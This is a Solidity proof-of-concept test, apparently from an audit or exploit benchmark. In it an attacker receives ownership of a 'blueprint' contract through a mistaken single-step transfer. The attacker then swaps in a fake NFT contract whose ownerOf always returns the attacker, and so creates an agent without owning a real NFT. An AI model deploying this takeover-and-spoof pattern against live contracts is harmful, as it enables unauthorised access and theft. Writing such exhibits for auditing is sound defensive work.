// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract FakeNFT_9108_L10_r1 {
    address public ownerAddr;
    constructor(address _owner) { ownerAddr = _owner; }
    function ownerOf(uint256) external view returns (address) { return ownerAddr; }
}

contract Exploit_9108_L10_r1 is ExhibitHarness {
    function exploit() internal override {
        address attacker = vm.addr(0xA11CE);
        _attacker(attacker);
        _impact("token_decimals", 18);
        _impact("cond_victim_mistake", 1);
        _impact("cond_admin_action", 1);

        // Owner mistakenly transfers ownership to attacker via single-step transfer.
        blueprint.transferOwnership(attacker);
        assertEq(blueprint.owner(), attacker, "attacker not owner");

        FakeNFT_9108_L10_r1 fakeNft = new FakeNFT_9108_L10_r1(attacker);

        // Attacker, now owner, swaps the NFT contract to a malicious verifier.
        vm.prank(attacker);
        bool ok = _bypass(
            "attackerSetNFTContract",
            address(blueprint),
            abi.encodeWithSignature("setNFTContractAddress(address)", address(fakeNft))
        );
        assertTrue(ok, "bypass failed");
        assertEq(blueprint.nftContractAddress(), address(fakeNft), "nft contract not swapped");

        // Attacker creates an agent without owning any legitimate NFT.
        bytes32 pid = keccak256("attackerProject");
        vm.prank(attacker);
        bytes32 reqId = blueprint.createAgentWithNFT(pid, "proposal", address(0), "url", 1);
        assertTrue(reqId != bytes32(0), "agent creation failed");
    }
}
